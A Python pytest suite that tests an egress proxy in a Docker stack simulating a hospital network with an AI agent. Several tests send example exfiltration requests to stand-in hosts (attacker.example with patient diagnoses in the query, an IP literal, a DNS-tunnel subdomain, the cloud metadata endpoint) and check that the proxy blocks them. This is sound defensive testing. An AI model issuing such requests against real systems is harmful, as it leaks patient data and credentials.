"""NET's container tests (specs/04-NET.md): the real proxy on the real networks. Needs Docker (set COMPOSE).

Uses the fixed subnets 10.89.78-82.0/24, so the demo stack must be down while it runs.
"""
import json
import os
import shlex
import subprocess
import uuid
from pathlib import Path

import pytest

pytestmark = pytest.mark.container
REPO = Path(__file__).parents[2]
PROJECT = "net-test"
COMPOSE = [*shlex.split(os.environ.get("COMPOSE", "docker compose")), "--project-directory", str(REPO), "-p", PROJECT,
           *[a for f in ("compose.log.yaml", "compose.world.yaml", "compose.net.yaml", "net/tests/compose.test.yaml")
             for a in ("-f", str(REPO / f))]]
CANARY = "CANARY-NETCTR-8H3M-27"  # synthetic
TOKENS = {"LOG_READ_TOKEN": "n-read-0003", "LOG_TOKEN_NET": "n-net-log-0003", "WORLD_READ_TOKEN": "n-world-0003",
          "MAIL_API_KEY": "synthetic-mail-key-0003", "FAX_API_KEY": "synthetic-fax-key-0003", "TF_BASE_URL": ""}
PROXY = {"twin-api": "http://10.89.78.2:3128", "stranger": "http://10.89.78.2:3128",
         "agent": "http://10.89.81.2:3128", "val-api": "http://10.89.82.2:3128"}
SEND = """
import json, sys, urllib.request as u, urllib.error
proxy, method, url, headers, body = sys.argv[1], sys.argv[2], sys.argv[3], json.loads(sys.argv[4]), sys.argv[5]
opener = u.build_opener(u.ProxyHandler({"http": proxy}) if proxy else u.ProxyHandler({}))
try:
    r = opener.open(u.Request(url, data=body.encode() or None, headers=headers, method=method), timeout=8)
    print(json.dumps({"status": r.status, "body": r.read().decode()[:300]}))
except u.HTTPError as e:
    print(json.dumps({"status": e.code, "body": e.read().decode()[:300]}))
except OSError as e:
    print(json.dumps({"status": 0, "body": repr(e)[:300]}))
"""
TUNNEL = """
import http.client, json, sys
c = http.client.HTTPConnection(sys.argv[1], 3128, timeout=8)
c.request("CONNECT", sys.argv[2])
r = c.getresponse()
print(json.dumps({"status": r.status, "body": r.read().decode()[:300]}))
"""
TCP = """
import socket, sys
try:
    socket.create_connection((sys.argv[1], int(sys.argv[2])), 3).close()
    print("open")
except OSError:
    print("closed")
"""
INSIDE = """
import os, sys, urllib.request as u
port = 80 if sys.argv[1] == "WORLD_READ_TOKEN" else 8000
r = u.Request(f"http://127.0.0.1:{port}{sys.argv[2]}", headers={"Authorization": "Bearer " + os.environ[sys.argv[1]]})
print(u.urlopen(r, timeout=5).read().decode())
"""


class Stack:
    def __init__(self, tmp: Path):
        self.layers, secrets = tmp / "layers", tmp / "secrets"
        self.layers.mkdir()
        secrets.mkdir()
        (secrets / "canary").write_text(CANARY + "\n")
        self.switch("")
        self.env = {**os.environ, **TOKENS, "LAYER_STATE_DIR": self.layers.as_posix(),
                    "NET_TEST_SECRETS": secrets.as_posix()}

    def compose(self, *args, check=True) -> subprocess.CompletedProcess:
        done = subprocess.run([*COMPOSE, *args], env=self.env, capture_output=True, text=True, encoding="utf-8",
                              stdin=subprocess.DEVNULL)
        assert done.returncode == 0 or not check, done.stderr[-3000:]
        return done

    def py(self, service, code, *args) -> str:
        return self.compose("exec", "-T", service, "python", "-c", code, *args).stdout.strip()

    def send(self, client, url, method="GET", headers=None, body="", proxy=True) -> dict:
        return json.loads(self.py(client, SEND, PROXY[client] if proxy else "", method, url,
                                  json.dumps(headers or {}), body))

    def tunnel(self, client, target) -> dict:
        return json.loads(self.py(client, TUNNEL, PROXY[client].split("//")[1].split(":")[0], target))

    def inside(self, service, token, path) -> dict:
        return json.loads(self.py(service, INSIDE, token, path))

    def inbox(self) -> list:
        return self.inside("world", "WORLD_READ_TOKEN", "/_world/inbox")["requests"]

    def switch(self, layers):
        (self.layers / "disable_layers.env").write_text(f"DISABLE_LAYERS={layers}\n")


@pytest.fixture(scope="module")
def stack(tmp_path_factory):
    s = Stack(tmp_path_factory.mktemp("net"))
    if subprocess.run([COMPOSE[0], "info"], capture_output=True, stdin=subprocess.DEVNULL).returncode != 0:
        pytest.skip(f"{COMPOSE[0]} is not running")
    s.compose("down", "-v", check=False)
    try:
        s.compose("up", "-d", "--build", "--wait")
        yield s
    finally:
        s.compose("down", "-v", check=False)


@pytest.fixture(autouse=True)
def clean(stack):
    stack.switch("")
    yield
    stack.switch("")


def fax(stack, key=None, **extra):
    return stack.send("twin-api", "http://fax-gw.hospital.internal/send", "POST",
                      {"X-Api-Key": key or TOKENS["FAX_API_KEY"], "Content-Type": "application/json", **extra},
                      json.dumps({"number": "+972-3-555-0101", "body": "summary"}))


def test_1_attacker_host_refused_and_world_saw_nothing(stack):
    out = stack.send("twin-api", "http://attacker.example/collect?d=pneumonia")
    assert out["status"] == 403 and json.loads(out["body"])["reason"] == "host_not_allowed"
    assert not [r for r in stack.inbox() if r["host"].endswith("attacker.example")]


def test_1b_ip_literal_and_dns_tunnel_refused(stack):
    for url, reason in (("http://198.51.100.7/c?d=pneumonia", "ip_literal"),
                        ("http://kawtambrgiqha3tfovww63tjme.t.attacker.example/", "host_not_allowed"),
                        ("http://169.254.169.254/latest/meta-data/", "ip_literal")):
        out = stack.send("twin-api", url)
        assert (out["status"], json.loads(out["body"])["reason"]) == (403, reason), url


def test_2_no_way_around_the_proxy(stack):
    for client in ("twin-api", "agent", "val-api"):
        for address in ("10.89.80.10", "1.1.1.1"):
            assert stack.py(client, TCP, address, "80") == "closed", (client, address)


def test_3_no_way_to_the_host_through_the_bridge(stack):
    assert stack.py("twin-api", TCP, "10.89.78.1", "8000") == "closed"


def test_4_clean_fax_reaches_world_once_without_our_headers(stack):
    before = len(stack.inbox())
    key = uuid.uuid4().hex
    outs = [fax(stack, **{"X-Idempotency-Key": key, "X-Hagever-Request": "req-ctr-1", "Proxy-Authorization": "x"})
            for _ in range(2)]
    assert [o["status"] for o in outs] == [200, 200], outs
    assert len({json.loads(o["body"])["id"] for o in outs}) == 1  # the same key: stored once
    got = stack.inbox()[before:]
    assert len(got) == 2
    for r in got:
        names = {k.lower() for k in r["headers"]}
        assert r["host"] == "fax-gw.hospital.internal" and r["path"] == "/send"
        assert "x-hagever-request" not in names and not any(n.startswith("proxy-") for n in names)


def test_4b_canary_and_wrong_key_refused(stack):
    out = stack.send("twin-api", "http://mail-gw.hospital.internal/send", "POST",
                     {"X-Api-Key": TOKENS["MAIL_API_KEY"]}, json.dumps({"to": "a", "subject": "s", "body": CANARY}))
    assert json.loads(out["body"])["reason"].startswith("secret_in_outbound")
    assert json.loads(fax(stack, key=TOKENS["MAIL_API_KEY"])["body"])["reason"] == "credential_wrong_host"


def test_5_net_off_lets_it_through_to_world_only(stack):
    stack.switch("NET")
    before = len(stack.inbox())
    assert stack.send("twin-api", "http://attacker.example/collect?d=pneumonia")["status"] == 200
    assert stack.send("twin-api", "http://198.51.100.7/c?d=pneumonia")["status"] == 404  # world has no page there
    hosts = [r["host"] for r in stack.inbox()[before:]]
    assert hosts == ["attacker.example", "198.51.100.7"]  # both played by world: no route to the real internet
    stack.switch("")
    assert stack.send("twin-api", "http://attacker.example/collect?d=x")["status"] == 403  # no restart


def test_unknown_client_gets_nothing(stack):
    out = stack.send("stranger", "http://records.hospital.internal/ward-a")
    assert (out["status"], json.loads(out["body"])["reason"]) == (403, "client_unknown")


def test_agent_and_val_api_reach_only_the_model_host(stack):
    for client in ("agent", "val-api"):
        out = stack.send(client, "http://records.hospital.internal/ward-a")
        assert json.loads(out["body"])["reason"] == "host_not_allowed", client
        for target in ("attacker.example:443", "records.hospital.internal:443", "tf.example.test:443"):
            out = stack.tunnel(client, target)  # TF_BASE_URL is empty here: the model route is closed too
            assert (out["status"], json.loads(out["body"])["reason"]) == (403, "connect_not_allowed"), (client, target)


def test_decisions_reach_log_and_the_chain_holds(stack):
    stack.send("twin-api", "http://attacker.example/collect?d=x", headers={"X-Hagever-Request": "req-ctr-9"})
    events = stack.inside("log-api", "LOG_READ_TOKEN", "/events?layer=NET&request_id=req-ctr-9")["events"]
    assert events and events[-1]["verdict"] == "block" and events[-1]["reasons"] == ["host_not_allowed"]
    assert events[-1]["touched"][0]["id"] == "http://attacker.example/collect"
    assert stack.inside("log-api", "LOG_READ_TOKEN", "/verify")["ok"] is True


def test_runs_unprivileged_and_refuses_broken_rules(stack):
    assert stack.compose("exec", "-T", "net-proxy", "id", "-u").stdout.strip() == "10014"
    broken = stack.compose("run", "--rm", "-T", "--no-deps", "-e", "RULES_PATH=/rules/missing.json", "net-proxy",
                           check=False)
    assert broken.returncode != 0
